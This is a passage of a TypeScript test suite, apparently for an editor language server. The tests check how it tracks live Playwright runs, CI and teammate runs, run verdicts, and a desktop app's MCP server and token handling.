    const { message } = await endRun(48, startTime);
    expect(message).toBe(
      "Local failure: getByRole('button', { name: 'Pay now' }) was not visible (pays, your run #48)",
    );
    await waitFor(() => (verdicts.some((v) => v.runId === 48) ? true : undefined));
    expect(verdicts.find((v) => v.runId === 48)?.ref).toBe(second.ref);
    // The instance was never asked for the ref the second command was built with.
    expect(refLookups.get(second.ref!)).toBeUndefined();
  });

  test('a command whose run never reached the instance is said once it ends, and is looked for no more', async () => {
    const reached = await runTests();
    const lost = await runTests();
    runDetails.set(43, editorRun(43, reached.ref, 'passed', '2026-09-27T12:00:00.000Z'));
    refRuns.set(reached.ref!, { id: 43, status: 'passed' });
    await runsClient.sendNotification('piwi/commandEnded', { ref: reached.ref, exitCode: 0 });
    await runsClient.sendNotification('piwi/commandEnded', { ref: lost.ref, exitCode: 1 });
    await waitFor(() => notices[0]);
    expect(notices).toEqual([
      {
        root: dir,
        severity: 'warning',
        message: `The run ended (exit code 1) but did not reach ${url}: is the Piwi reporter in the Playwright config?`,
        key: 'reporter-missing',
      },
    ]);
    // Once the wait is over, the instance is not asked for either command's run again.
    const asked = [refLookups.get(reached.ref!), refLookups.get(lost.ref!)];
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect([refLookups.get(reached.ref!), refLookups.get(lost.ref!)]).toEqual(asked);
    expect(asked[1]).toBeGreaterThan(0);
  });

  /** A test of `pays`'s spec failing in run `runId`, laid over run #41. */
  const paysFailure = (executionId: number, testCaseId: number, title: string, runId: number, isNew: boolean) => ({
    executionId,
    testCaseId,
    clusterId: null,
    title,
    file: 'tests/checkout.spec.ts',
    line: 3,
    status: 'failed',
    headline: 'Failed',
    location: null,
    message: null,
    frames: [],
    traces: [],
    screenshot: null,
    source: runId === 41 ? 'baseline' : 'overlay',
    runId,
    browserName: 'chromium',
    isNew,
  });

  test('the tests of the editor’s own run show as running, then with their result, until the run is read', async () => {
    const command = await runTests();
    const startTime = '2026-09-27T14:00:00.000Z';
    runDetails.set(60, editorRun(60, command.ref, 'running', startTime));
    refRuns.set(command.ref!, { id: 60, status: 'running' });
    await waitFor(() => statuses.find((s) => s.contexts[0]?.live?.runId === 60));
    await waitFor(() => (runStreams.get(60)?.size ? true : undefined));
    const testLine = async () => {
      const summary = (await runsClient.sendRequest('piwi/fileSummary', {
        uri: uri('tests/checkout.spec.ts'),
      })) as FileSummary;
      return summary.lines.find((l) => l.status !== undefined);
    };

    // A test begins, named by its title in its spec.
    const before = statuses.length;
    pushRunEvent(60, 'test-begin', { title: 'pays', filePath: 'tests/checkout.spec.ts', browser: 'chromium' });
    const began = await waitFor(
      () => statuses.slice(before).find((s) => s.contexts[0]?.liveTests?.length)?.contexts[0],
    );
    expect(began.liveTests).toEqual([{ testCaseId: 1, status: 'running' }]);
    expect(await testLine()).toMatchObject({ line: 2, status: 'running' });
    expect((await testLine())?.title).toMatch(/^running in your run #60 · /);

    // It passes again on a retry of its serial group: the instance says no attempt failed, so it passed.
    pushRunEvent(60, 'test-completed', {
      title: 'pays',
      filePath: 'tests/checkout.spec.ts',
      testCaseId: 1,
      status: 'passed',
      retries: 1,
      passedAfterFailure: false,
      browser: 'chromium',
    });
    await waitFor(() =>
      statuses[statuses.length - 1]?.contexts[0]?.liveTests?.[0]?.status === 'passed' ? true : undefined,
    );

    // It passes on its third attempt, after a failed one, as an older instance's attempt history tells: flaky.
    pushRunEvent(60, 'test-completed', {
      title: 'pays',
      filePath: 'tests/checkout.spec.ts',
      testCaseId: 1,
      status: 'passed',
      retries: 2,
      attempts: [
        { retry: 0, status: 'passed' },
        { retry: 1, status: 'failed' },
        { retry: 2, status: 'passed' },
      ],
      browser: 'chromium',
    });
    await waitFor(() =>
      statuses[statuses.length - 1]?.contexts[0]?.liveTests?.[0]?.status === 'flaky' ? true : undefined,
    );
    expect(await testLine()).toMatchObject({ status: 'flaky' });
    expect((await testLine())?.title).toMatch(/^flaky in your run #60 · /);

    // The run ends and is read: the test shows the latest run's result again.
    runDetails.set(60, { ...runDetails.get(60), status: 'passed', passedTests: 2 });
    const seen = statuses.length;
    pushRunEvent(60, 'run-finished', { status: 'passed', totalTests: 2, passedTests: 2, failedTests: 0 });
    const ended = await waitFor(() => statuses.slice(seen).find((s) => s.contexts[0]?.live === null));
    expect(ended.contexts[0]!.liveTests).toBeUndefined();
    expect((await testLine())?.status).not.toBe('flaky');
  });

  test('a test of the run the instance says may be stuck says so while it runs, never while it stands stopped', async () => {
    const command = await runTests();
    runDetails.set(67, editorRun(67, command.ref, 'running', '2026-09-27T15:00:00.000Z'));
    refRuns.set(command.ref!, { id: 67, status: 'running' });
    await waitFor(() => statuses.find((s) => s.contexts[0]?.live?.runId === 67));
    await waitFor(() => (runStreams.get(67)?.size ? true : undefined));
    const testLine = async () => {
      const summary = (await runsClient.sendRequest('piwi/fileSummary', {
        uri: uri('tests/checkout.spec.ts'),
      })) as FileSummary;
      return summary.lines.find((l) => l.status !== undefined);
    };
    const latest = () => statuses[statuses.length - 1]?.contexts[0];
    const attempt = { title: 'pays', location: 'tests/checkout.spec.ts:3:5', browser: 'chromium', repeatEachIndex: 0 };

    pushRunEvent(67, 'test-begin', { ...attempt, filePath: 'tests/checkout.spec.ts' });
    await waitFor(() => (latest()?.liveTests?.length ? true : undefined));
    pushRunEvent(67, 'test-stuck', { ...attempt, elapsedMs: 150_000, usualMs: 40_000 });
    const stuck = await waitFor(() => (latest()?.live?.stuck === 1 ? latest() : undefined));
    expect(stuck.liveTests).toEqual([
      { testCaseId: 1, status: 'running', stuck: 'Stuck? running over 2 min, usually 40 s' },
    ]);
    expect((await testLine())?.title).toMatch(/^Stuck\? running over 2 min, usually 40 s, in your run #67 · /);

    // A stop of the attempt hides it, and its going on shows it again.
    pushRunEvent(67, 'test-stopped', { ...attempt, stop: { kind: 'pause' } });
    await waitFor(() => (latest()?.live && latest()?.live?.stuck === undefined ? true : undefined));
    expect(latest()?.liveTests).toEqual([{ testCaseId: 1, status: 'running' }]);
    pushRunEvent(67, 'test-resumed', attempt);
    await waitFor(() => (latest()?.live?.stuck === 1 ? true : undefined));

    // The stream's catch-up replays the begin with what the instance said since: the attempt stays stuck.
    pushRunEvent(67, 'test-begin', {
      ...attempt,
      filePath: 'tests/checkout.spec.ts',
      stuck: { elapsedMs: 150_000, usualMs: 40_000 },
      stop: null,
    });
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(latest()?.live?.stuck).toBe(1);

    // Its end ends it.
    pushRunEvent(67, 'test-completed', {
      ...attempt,
      filePath: 'tests/checkout.spec.ts',
      testCaseId: 1,
      status: 'passed',
    });
    await waitFor(() => (latest()?.liveTests?.[0]?.status === 'passed' ? true : undefined));
    expect(latest()?.live?.stuck).toBeUndefined();
    expect(latest()?.liveTests).toEqual([{ testCaseId: 1, status: 'passed' }]);

    // The run ends and is read.
    runDetails.set(67, { ...runDetails.get(67), status: 'passed', passedTests: 2 });
    const seen = statuses.length;
    pushRunEvent(67, 'run-finished', { status: 'passed', totalTests: 2, passedTests: 2, failedTests: 0 });
    await waitFor(() => statuses.slice(seen).find((s) => s.contexts[0]?.live === null));
  });

  test('a CI run of the branch in progress is a read-only session, each running test’s call a CI position', async () => {
    const startTime = '2026-09-27T12:00:00.000Z';
    runDetails.set(66, {
      id: 66,
      status: 'running',
      branch: 'main',
      startTime,
      metadata: { piwiOrigin: { kind: 'ci' } },
      totalTests: 3,
      passedTests: 0,
      failedTests: 0,
      skippedTests: 0,
      didNotRunTests: 0,
    });
    pushInstanceEvent({ type: 'run-started', runId: 66, projectId: 7 });
    const first = await waitFor(() => ciHeard.find((s) => s.runId === 66));
    expect(first).toMatchObject({
      name: 'CI run #66',
      branch: 'main',
      url: expect.stringMatching(/\/test-runs\/66$/),
      summary: '0 of 3 tests',
      tests: [],
      ended: false,
    });
    // The context follows it as its run in progress too: one connection to the run's stream serves both.
    await waitFor(() => statuses.find((s) => s.contexts[0]?.live?.runId === 66));
    await waitFor(() => (runStreams.get(66)?.size === 1 ? true : undefined));
    await new Promise((r) => setTimeout(r, 50));
    expect(runStreams.get(66)?.size).toBe(1);

    // What leaves the session as the client holds it tells the client nothing: the same tally, the same live view.
    const told = ciHeard.length;
    const tally = { totalTests: 3, passedTests: 0, failedTests: 0, skippedTests: 0, didNotRunTests: 0 };
    pushInstanceEvent({ type: 'run-progress', runId: 66, projectId: 7, ...tally });
    pushRunEvent(66, 'run-progress', { status: 'running', ...tally });
    pushRunEvent(66, 'live-view', { enabled: false, keyed: false });
    await new Promise((r) => setTimeout(r, 700));
    expect(ciHeard.slice(told)).toEqual([]);

    pushRunEvent(66, 'live-view', { enabled: true, keyed: true });
    pushRunEvent(66, 'test-begin', {
      title: 'pays',
      filePath: 'tests/checkout.spec.ts',
      location: 'tests/checkout.spec.ts:3:1',
      workerIndex: 0,
      parallelIndex: 0,
      shardIndex: null,
      retries: 0,
      browser: { projectName: 'chromium' },
    });
    pushRunEvent(66, 'step-begin', {
      title: 'Click',
      subtitle: "getByRole('button', { name: 'Pay now' })",
      location: '/ci/work/shop/tests/checkout.spec.ts:5:20',
      workerIndex: 0,
      shardIndex: null,
      stepCategory: 'pw:api',
    });
    const running = await waitFor(() => [...ciHeard].reverse().find((s) => s.runId === 66 && s.tests[0]?.at)?.tests[0]);
    expect(running).toMatchObject({
      title: ['pays'],
      line: 2,
      status: 'running',
      lane: 1,
      at: {
        line: 4,
        character: 19,
        text: "CI run #66 · worker 1: Click getByRole('button', { name: 'Pay now' })",
      },
      watch: expect.stringMatching(/\/test-runs\/66\?watch=1$/),
    });
    expect(fileURLToPath(running.uri!)).toBe(fs.realpathSync(path.join(dir, 'tests/checkout.spec.ts')));
    expect(running.at!.uri).toBe(running.uri);

    // The test's line keeps its own result, and names the CI run beside it: never the developer's tests running.
    await waitFor(() => statuses.find((s) => s.contexts[0]?.liveTests?.some((t) => t.status === 'running')));
    const summary = (await runsClient.sendRequest('piwi/fileSummary', {
      uri: uri('tests/checkout.spec.ts'),
    })) as FileSummary;
    const line = summary.lines.find((l) => l.line === 2 && l.status !== undefined);
    expect(line?.status).not.toBe('running');
    expect(line?.title).toMatch(/ · running in CI run #66 · /);

    // The run ends: the session's last notification.
    runDetails.set(66, { ...runDetails.get(66), status: 'passed', passedTests: 3 });
    pushRunEvent(66, 'run-finished', { status: 'passed', totalTests: 3, passedTests: 3, failedTests: 0 });
    pushInstanceEvent({ type: 'run-finished', runId: 66, projectId: 7, status: 'passed' });
    const ended = await waitFor(() => ciHeard.find((s) => s.runId === 66 && s.ended));
    expect(ended).toMatchObject({ progress: { status: 'passed' }, watchable: false });
    expect(ended.tests[0]).toMatchObject({ at: null, watch: null });
    await waitFor(() => (statuses[statuses.length - 1]?.contexts[0]?.live === null ? true : undefined));
    // Its verdict names it as the branch's CI run, which the client's run notifications scope may leave unsaid.
    const verdict = await waitFor(() => verdicts.find((v) => v.runId === 66));
    expect(verdict).toMatchObject({
      origin: 'ci',
      branch: 'main',
      passed: 3,
      failed: 0,
      verdict: { title: 'CI run #66 on main', text: '3 passed, 0 failed', failing: false },
    });
  });

  test('a teammate’s run of the branch in progress is named beside a test’s result, never drawn as running', async () => {
    const run = {
      id: 69,
      status: 'running',
      branch: 'main',
      startTime: '2026-09-27T12:20:00.000Z',
      metadata: {},
      totalTests: 2,
      passedTests: 0,
      failedTests: 0,
      skippedTests: 0,
      didNotRunTests: 0,
    };
    runDetails.set(69, run);
    pushInstanceEvent({ type: 'run-started', runId: 69, projectId: 7 });
    await waitFor(() => statuses.find((s) => s.contexts[0]?.live?.runId === 69));
    expect(statuses[statuses.length - 1]!.contexts[0]!.live).toMatchObject({ own: false });
    await waitFor(() => (runStreams.get(69)?.size === 1 ? true : undefined));

    pushRunEvent(69, 'test-begin', { title: 'pays', filePath: 'tests/checkout.spec.ts', browser: 'chromium' });
    await waitFor(() => statuses.find((s) => s.contexts[0]?.liveTests?.some((t) => t.status === 'running')));
    const summary = (await runsClient.sendRequest('piwi/fileSummary', {
      uri: uri('tests/checkout.spec.ts'),
    })) as FileSummary;
    const line = summary.lines.find((l) => l.line === 2 && l.status !== undefined);
    expect(line?.status).not.toBe('running');
    expect(line?.title).toMatch(/ · running in run #69 · /);
    expect(line?.title).not.toMatch(/your run #69/);

    runDetails.set(69, { ...run, status: 'passed', passedTests: 2 });
    pushRunEvent(69, 'run-finished', { status: 'passed', totalTests: 2, passedTests: 2, failedTests: 0 });
    await waitFor(() => (statuses[statuses.length - 1]?.contexts[0]?.live === null ? true : undefined));
    runDetails.delete(69);
  });

  test('an initializing run of the branch has its stream opened once it runs, not while it initializes', async () => {
    const run = {
      id: 64,
      status: 'initializing',
      branch: 'main',
      startTime: '2026-09-27T12:30:00.000Z',
      metadata: {},
      totalTests: 0,
      passedTests: 0,
      failedTests: 0,
      skippedTests: 0,
      didNotRunTests: 0,
    };
    runDetails.set(64, run);
    pushInstanceEvent({ type: 'run-initializing', runId: 64, projectId: 7 });
    await waitFor(() => statuses.find((s) => s.contexts[0]?.live?.runId === 64));
    expect(statuses[statuses.length - 1]!.contexts[0]!.live).toMatchObject({ status: 'initializing' });
    await new Promise((r) => setTimeout(r, 1_500));
    expect(runStreamOpens.get(64)).toBeUndefined();

    runDetails.set(64, { ...run, status: 'running', totalTests: 2 });
    pushInstanceEvent({ type: 'run-started', runId: 64, projectId: 7 });
    await waitFor(() => (runStreams.get(64)?.size === 1 ? true : undefined));
    await waitFor(() =>
      statuses.find((s) => s.contexts[0]?.live?.runId === 64 && s.contexts[0].live.status === 'running'),
    );
    expect(runStreamOpens.get(64)).toBe(1);

    runDetails.set(64, { ...runDetails.get(64), status: 'passed', passedTests: 2 });
    pushRunEvent(64, 'run-finished', { status: 'passed', totalTests: 2, passedTests: 2, failedTests: 0 });
    await waitFor(() => (statuses[statuses.length - 1]?.contexts[0]?.live === null ? true : undefined));
    runDetails.delete(64);
  });

  test('the run of a test started here has its stream when it starts before its first read came back', async () => {
    const command = await runTests();
    const run = editorRun(65, command.ref, 'initializing', '2026-09-27T12:40:00.000Z');
    runDetails.set(65, run);
    detailsDelayMs = 300;
    try {
      pushInstanceEvent({ type: 'run-initializing', runId: 65, projectId: 7 });
      // Its global setup is short: the run starts while the read the first event asked for is on its way.
      await new Promise((r) => setTimeout(r, 50));
      runDetails.set(65, { ...run, status: 'running' });
      pushInstanceEvent({ type: 'run-started', runId: 65, projectId: 7 });
      await waitFor(() => (runStreams.get(65)?.size === 1 ? true : undefined), 2_000);
      await new Promise((r) => setTimeout(r, 400));
      expect(statuses[statuses.length - 1]!.contexts[0]!.live).toMatchObject({
        runId: 65,
        status: 'running',
        own: true,
      });
      expect(runStreamOpens.get(65)).toBe(1);
    } finally {
      detailsDelayMs = 0;
    }

    runDetails.set(65, { ...runDetails.get(65), status: 'passed', passedTests: 2 });
    pushRunEvent(65, 'run-finished', { status: 'passed', totalTests: 2, passedTests: 2, failedTests: 0 });
    await waitFor(() => (statuses[statuses.length - 1]?.contexts[0]?.live === null ? true : undefined));
    runDetails.delete(65);
  });

  test('an initializing run of the branch that starts before its first read came back has its stream', async () => {
    const run = {
      id: 66,
      status: 'initializing',
      branch: 'main',
      startTime: '2026-09-27T12:50:00.000Z',
      metadata: {},
      totalTests: 2,
      passedTests: 0,
      failedTests: 0,
      skippedTests: 0,
      didNotRunTests: 0,
    };
    runDetails.set(66, run);
    detailsDelayMs = 300;
    try {
      pushInstanceEvent({ type: 'run-initializing', runId: 66, projectId: 7 });
      await new Promise((r) => setTimeout(r, 50));
      runDetails.set(66, { ...run, status: 'running' });
      pushInstanceEvent({ type: 'run-started', runId: 66, projectId: 7 });
      await waitFor(() => (runStreams.get(66)?.size === 1 ? true : undefined), 2_000);
      await new Promise((r) => setTimeout(r, 400));
      expect(statuses[statuses.length - 1]!.contexts[0]!.live).toMatchObject({ runId: 66, status: 'running' });
    } finally {
      detailsDelayMs = 0;
    }

    runDetails.set(66, { ...runDetails.get(66), status: 'passed', passedTests: 2 });
    pushRunEvent(66, 'run-finished', { status: 'passed', totalTests: 2, passedTests: 2, failedTests: 0 });
    await waitFor(() => (statuses[statuses.length - 1]?.contexts[0]?.live === null ? true : undefined));
    runDetails.delete(66);
  });

  test('a run started here says what it changed once it ended and was read', async () => {
    // Before it: run #41 fails `removes a row` and `pays`.
    runsLaidOver = {
      run: { ...MAIN_RUN, origin: 'ci' },
      overlays: [],
      failures: [ROW_FAILURE, paysFailure(960, 1, 'pays', 41, false)],
      resolved: [],
    };
    await runsClient.sendRequest('piwi/refreshRun');
    // `pays` failed on its own line, where its diagnostic says why: the line above marks it alone.
    const before = (await runsClient.sendRequest('piwi/fileSummary', {
      uri: uri('tests/checkout.spec.ts'),
    })) as FileSummary;
    const pays = before.lines.find((l) => l.status === 'failed')!;
    expect(pays.failure).toMatchObject({ diagnosed: true });
    expect(before.lines.filter((l) => l.line === pays.failure!.line).map((l) => l.title)).toContain('✗ Failed here');
    const command = await runTests();
    const startTime = '2026-09-27T15:00:00.000Z';
    runDetails.set(61, editorRun(61, command.ref, 'running', startTime));
    refRuns.set(command.ref!, { id: 61, status: 'running' });
    await waitFor(() => statuses.find((s) => s.contexts[0]?.live?.runId === 61));

    // It passes `removes a row`, fails `pays` again, and fails `pays by card`, which passed in run #41.
    runDetails.set(61, { ...runDetails.get(61), status: 'failed', passedTests: 1, failedTests: 2 });
    runsLaidOver = {
      run: { ...MAIN_RUN, origin: 'ci' },
      overlays: [
        {
          id: 61,
          status: 'failed',
          origin: 'editor',
          isFullRun: false,
          startTime,
          commit: null,
          totalTests: 3,
          passedTests: 1,
          failedTests: 2,
          flakyTests: 0,
          skippedTests: 0,
        },
      ],
      failures: [paysFailure(1061, 1, 'pays', 61, false), paysFailure(1062, 2, 'pays by card', 61, true)],
      resolved: [
        {
          testCaseId: 3,
          title: 'removes a row',
          file: 'tests/rows.spec.ts',
          line: 4,
          browserName: 'chromium',
          runId: 61,
          executionId: 1063,
          baselineExecutionId: 900,
        },
      ],
    };
    pushInstanceEvent({ type: 'run-finished', runId: 61, projectId: 7, status: 'failed' });
    const verdict = await waitFor(() => verdicts.find((v) => v.runId === 61));
    expect(verdict).toEqual({
      root: dir,
      runId: 61,
      origin: 'editor',
      ref: command.ref,
      url: `${url}/test-runs/61`,
      passed: 1,
      failed: 2,
      flaky: 0,
      skipped: 0,
      fixed: 1,
      stillFailing: ['checkout.spec.ts › pays'],
      newFailures: ['checkout.spec.ts › pays by card'],
      stillFailingCount: 1,
      newFailureCount: 1,
      // Worded once, for both clients.
      verdict: {
        title: 'run #61',
        text: '1 of 2 CI failures fixed, 1 still failing (checkout.spec.ts › pays) · 1 new failure (checkout.spec.ts › pays by card)',
        failing: true,
        always: false,
        actions: ['failures', 'dashboard', 'rerun'],
      },
    });
    // Said once, whatever else reads the run again.
    await runsClient.sendRequest('piwi/refreshRun');
    pushInstanceEvent({ type: 'run-finished', runId: 61, projectId: 7, status: 'failed' });
    await new Promise((resolve) => setTimeout(resolve, 800));
    expect(verdicts.filter((v) => v.runId === 61)).toHaveLength(1);
  });

  /** The command that runs `pays` three times, by its location. */
  const verifyPays = async () =>
    (await runsClient.sendRequest('piwi/runArgs', {
      uri: uri('tests/checkout.spec.ts'),
      testIds: [],
      locations: ['tests/checkout.spec.ts:3'],
      repeat: 3,
    })) as RunCommand;

  test('a run of a test three times says how many of its runs passed, counted from its stream', async () => {
    const command = await verifyPays();
    expect(command.command).toBe(`npx playwright test "^${dir}/tests/checkout.spec.ts:3" --repeat-each=3 --retries=0`);
    expect(command.env).toEqual({
      PIWI_ORIGIN: 'editor',
      PIWI_ORIGIN_REF: command.ref,
      PIWI_RUN_CHANNEL: RECORD_CHANNEL,
    });
    const startTime = '2026-09-27T16:00:00.000Z';
    runDetails.set(62, editorRun(62, command.ref, 'running', startTime));
    refRuns.set(command.ref!, { id: 62, status: 'running' });
    await waitFor(() => statuses.find((s) => s.contexts[0]?.live?.runId === 62));
    await waitFor(() => (runStreams.get(62)?.size ? true : undefined));

    // The stream brings each of the three runs, and a catch-up sends one again.
    const result = (status: string, executionId: number, repeatEachIndex: number) => ({
      title: 'pays',
      filePath: 'tests/checkout.spec.ts',
      testCaseId: 1,
      status,
      retries: 0,
      repeatEachIndex,
      browser: 'chromium',
      executionId,
    });
    pushRunEvent(62, 'test-completed', result('passed', 1201, 0));
    pushRunEvent(62, 'test-completed', result('failed', 1202, 1));
    pushRunEvent(62, 'test-completed', result('passed', 1203, 2));
    pushRunEvent(62, 'test-completed', result('passed', 1201, 0));
    runDetails.set(62, { ...runDetails.get(62), status: 'failed', totalTests: 3, passedTests: 2, failedTests: 1 });
    pushRunEvent(62, 'run-finished', { status: 'failed', totalTests: 3, passedTests: 2, failedTests: 1 });
    pushInstanceEvent({ type: 'run-finished', runId: 62, projectId: 7, status: 'failed' });
    const verdict = await waitFor(() => verdicts.find((v) => v.runId === 62));
    expect(verdict).toMatchObject({ runId: 62, failed: 1, repeat: { verdict: 'Failed 1 of 3', failed: true } });

    // A run of each test once says what it changed alone.
    expect(verdicts.find((v) => v.runId === 61)?.repeat).toBeUndefined();
  });

  test('a run started here whose tests were ended at a stop says how many, as its own process counted them', async () => {
    const command = await runTests();
    // The run's own process, on the channel the command names: one test of it was ended at a stop.
    const channel = parseRecordChannel(command.env!.PIWI_RUN_CHANNEL)!;
    const main = net.connect(channel.path);
    const send = (message: unknown) => main.write(`${JSON.stringify(message)}\n`);
    send({
      type: 'run-begin',
      token: channel.token,
      ref: command.ref,
      cwd: dir,
      pid: 1,
      playwright: '1.64.1',
      reporter: '0.70.0',
      total: 2,
      workers: 1,
      shard: null,
    });
    send({
      type: 'run-end',
      status: 'passed',
      failure: null,
      done: 2,
      failed: 0,
      flaky: 0,
      skipped: 1,
      endedAtStop: 1,
    });
    const startTime = '2026-09-27T17:00:00.000Z';
    runDetails.set(63, editorRun(63, command.ref, 'running', startTime));
    refRuns.set(command.ref!, { id: 63, status: 'running' });
    await waitFor(() => statuses.find((s) => s.contexts[0]?.live?.runId === 63));
    runDetails.set(63, { ...runDetails.get(63), status: 'passed', passedTests: 1, skippedTests: 1 });
    pushInstanceEvent({ type: 'run-finished', runId: 63, projectId: 7, status: 'passed' });
    const verdict = await waitFor(() => verdicts.find((v) => v.runId === 63));
    expect(verdict).toMatchObject({ runId: 63, ref: command.ref, passed: 1, skipped: 1, endedAtStop: 1 });
    main.destroy();
  });

  test('a run of a test three times that reached no instance says from its exit code how it went', async () => {
    const command = await verifyPays();
    const seen = notices.length;
    await runsClient.sendNotification('piwi/commandEnded', { ref: command.ref, exitCode: 0 });
    await waitFor(() => (notices.length >= seen + 2 ? true : undefined));
    expect(notices.slice(seen)).toEqual([
      {
        root: dir,
        severity: 'warning',
        message: `The run ended (exit code 0) but did not reach ${url}: is the Piwi reporter in the Playwright config?`,
        key: 'reporter-missing',
      },
      { root: dir, severity: 'information', message: 'None of 3 runs failed: tests/checkout.spec.ts:3' },
    ]);
  });

  test('piwi/refreshRun reads the latest run again and answers the status', async () => {
    const before = (await runsClient.sendRequest('piwi/runStatus')) as RunStatusResult;
    await new Promise((resolve) => setTimeout(resolve, 5));
    const reads = runsReads;
    const after = (await runsClient.sendRequest('piwi/refreshRun')) as RunStatusResult;
    expect(runsReads).toBeGreaterThan(reads);
    expect(after.contexts[0]).toMatchObject({ run: { id: 41 }, stream: 'live', live: null });
    expect(Date.parse(after.contexts[0]!.updatedAt!)).toBeGreaterThan(Date.parse(before.contexts[0]!.updatedAt!));
    expect(await runsClient.sendRequest('piwi/runStatus')).toEqual(after);
  });

  test('a command’s run is looked for seldom while the stream is connected, and every poll while it is down', async () => {
    const at = Date.now();
    const command = await runTests();
    const ref = command.ref!;
    // The stream announces the run: the instance is asked for it ten polls apart.
    await new Promise((resolve) => setTimeout(resolve, 250));
    expect(refLookups.get(ref)).toBeUndefined();
    await waitFor(() => refLookups.get(ref));
    expect(Date.now() - at).toBeGreaterThanOrEqual(450);
    // The stream drops: every poll, until it is open again.
    for (const res of instanceStreams) res.end();
    await waitFor(async () => {
      const s = (await runsClient.sendRequest('piwi/runStatus')) as RunStatusResult;
      return s.contexts[0]?.stream === 'polling' ? true : undefined;
    });
    const asked = refLookups.get(ref)!;
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(refLookups.get(ref)!).toBeGreaterThanOrEqual(asked + 3);
    await waitFor(async () => {
      const s = (await runsClient.sendRequest('piwi/runStatus')) as RunStatusResult;
      return s.contexts[0]?.stream === 'live' ? true : undefined;
    });
  });
});

describe('a live run whose stream closed', () => {
  test('is read again within the active interval while the instance’s stream is connected', async () => {
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopLive = startServer(createConnection(toServer, toClient), {
      env: {
        PIWI_DASHBOARD_URL: url,
        PIWI_PROJECT_NAME: 'Acme Mugs',
        PIWI_API_KEY: RUNS_KEY,
        PIWI_DESKTOP_CONFIG: '/nonexistent',
      },
      debounceMs: 10,
      // A run in progress is read every 100 ms; with the stream connected, the latest run every 2 s.
      runPollMs: 400,
    });
    const liveClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    const statuses: RunStatusResult[] = [];
    liveClient.onNotification('piwi/runStatusChanged', (p: RunStatusResult) => {
      statuses.push(p);
    });
    liveClient.listen();
    try {
      await liveClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await liveClient.sendNotification('initialized', {});
      await waitFor(async () => {
        const s = (await liveClient.sendRequest('piwi/runStatus')) as RunStatusResult;
        return s.contexts[0]?.run && s.contexts[0].stream === 'live' ? s : undefined;
      });

      // A run on the branch starts; its own stream answers 404, and is not opened again.
      const run = {
        id: 70,
        status: 'running',
        branch: 'main',
        startTime: '2026-09-27T13:00:00.000Z',
        metadata: {},
        totalTests: 2,
        passedTests: 0,
        failedTests: 0,
        skippedTests: 0,
        didNotRunTests: 0,
      };
      goneRunStreams.set(70, 0);
      runDetails.set(70, run);
      pushInstanceEvent({ type: 'run-started', runId: 70, projectId: 7 });
      await waitFor(() => (statuses.some((s) => s.contexts[0]?.live?.runId === 70) ? true : undefined));
      await waitFor(() => (goneRunStreams.get(70) ? true : undefined));

      // It ends without a word from either stream, just after a read.
      const reads = runsReads;
      await waitFor(() => (runsReads > reads ? true : undefined), 3_000);
      const seen = statuses.length;
      runDetails.set(70, { ...run, status: 'passed', passedTests: 2 });
      const at = Date.now();
      const ended = await waitFor(() => statuses.slice(seen).find((s) => s.contexts[0]?.live === null), 3_000);
      expect(Date.now() - at).toBeLessThan(1_000);
      expect(ended.contexts[0]).toMatchObject({ stream: 'live', live: null });
    } finally {
      stopLive();
      liveClient.dispose();
      goneRunStreams.delete(70);
      runDetails.delete(70);
    }
  });
});

describe('the desktop app', () => {
  test('is picked up when it starts, with the project linked to the folder, and offered to Connect', async () => {
    const desktopFile = path.join(dir, '.desktop.json');
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopDesktop = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DESKTOP_CONFIG: desktopFile },
      debounceMs: 10,
      desktopWatchMs: 20,
    });
    const desktopClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    desktopClient.listen();
    try {
      await desktopClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await desktopClient.sendNotification('initialized', {});
      const before = await waitFor(async () => {
        const s = (await desktopClient.sendRequest('piwi/status')) as StatusResult;
        return s.contexts[0]?.problem ? s : undefined;
      });
      expect(before.contexts[0]).toMatchObject({ connected: false, source: null });
      expect(await desktopClient.sendRequest('piwi/desktop')).toEqual({ url: null, projects: [], linked: null });

      fs.writeFileSync(desktopFile, JSON.stringify({ url, token: 'pd_desktop', projects: [{ id: 7, path: dir }] }));
      const after = await waitFor(async () => {
        const s = (await desktopClient.sendRequest('piwi/status')) as StatusResult;
        return s.contexts[0]?.connected ? s : undefined;
      });
      expect(after.contexts[0]).toMatchObject({ source: 'desktop', projectName: 'Acme Mugs', serverUrl: url });
      expect(await desktopClient.sendRequest('piwi/desktop')).toEqual({
        url,
        projects: [{ id: 7, name: 'Acme Mugs' }],
        linked: { id: 7, name: 'Acme Mugs' },
      });
      // The desktop app's MCP server takes its token, whichever way the agent is set to sign in.
      await desktopClient.sendNotification('piwi/setCredentials', { mcpAuthorization: 'sign-in' });
      // Said to be the desktop app's, whose run tools a client listing its own runs' server leaves out
      // (`?runs=off`); the address any client copies stays whole.
      expect(((await desktopClient.sendRequest('piwi/mcp')) as McpServersResult).servers).toEqual([
        expect.objectContaining({
          url: `${url}/mcp`,
          headers: { Authorization: 'Bearer pd_desktop' },
          authorization: 'key',
          desktop: true,
        }),
      ]);
      await desktopClient.sendRequest('piwi/agents', { enabled: true });
      expect(((await desktopClient.sendRequest('piwi/mcp')) as McpServersResult).servers).toEqual([
        expect.objectContaining({ url: `${url}/mcp`, desktop: true }),
      ]);
      await desktopClient.sendRequest('piwi/agents', { enabled: false });
    } finally {
      fs.rmSync(desktopFile, { force: true });
      stopDesktop();
      desktopClient.dispose();
    }
  });
});

describe('the desktop app’s MCP server for the agent', () => {
  test('is offered with the token only when the server proved it holds the token', async () => {
    const impostor = http.createServer((_req, res) => res.end('{}'));
    await new Promise<void>((resolve) => impostor.listen(0, '127.0.0.1', resolve));
    const impostorUrl = `http://127.0.0.1:${(impostor.address() as AddressInfo).port}`;
    const desktopFile = path.join(dir, '.desktop-unproven.json');
    fs.writeFileSync(desktopFile, JSON.stringify({ url: impostorUrl, token: 'pd_desktop', projects: [] }));
